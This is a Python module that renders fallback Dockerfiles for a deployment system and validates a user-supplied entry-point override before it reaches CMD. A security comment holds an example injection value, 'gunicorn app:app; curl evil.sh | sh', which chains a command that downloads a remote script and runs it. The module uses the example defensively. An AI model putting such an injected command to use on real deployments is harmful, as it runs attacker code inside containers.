"""Fallback Dockerfile rendering for custom and generic projects."""
from __future__ import annotations
import re
from ..exceptions import DeploymentValidationError
from core.global_settings.config import MIRROR_DOCKER
from deployments.common.security import validate_shell_command
from .common import _replace_cmd

def _render_generic(platform, dockerfile_template, tar_stream, config, logger):
    entry_point_override = None
    if config is not None:
        runtime_options = dict(getattr(config, "runtime_options", None) or {})
        catalog_managed = bool(runtime_options.get("catalog_managed"))
        dockerfile_owns_entrypoint = bool(
            re.search(
                r"^\s*ENTRYPOINT\s+",
                dockerfile_template,
                flags=re.MULTILINE | re.IGNORECASE,
            )
        )
        # A catalog Dockerfile is the server-owned executable manifest. When
        # it declares ENTRYPOINT itself, an old compatibility entry_point value
        # must never reach _replace_cmd(), because that function removes the
        # Dockerfile ENTRYPOINT before replacing CMD. This is a last-line
        # renderer guard in addition to deployment-profile normalization and
        # DeployService hardening.
        ignore_stale_catalog_entrypoint = (
            catalog_managed and dockerfile_owns_entrypoint
        )

        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD. Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep and not ignore_stale_catalog_entrypoint:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
    rendered = dockerfile_template.replace("{MIRROR_DOCKER}", MIRROR_DOCKER)
    if entry_point_override:
        rendered = _replace_cmd(rendered, entry_point_override)
    return rendered


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------
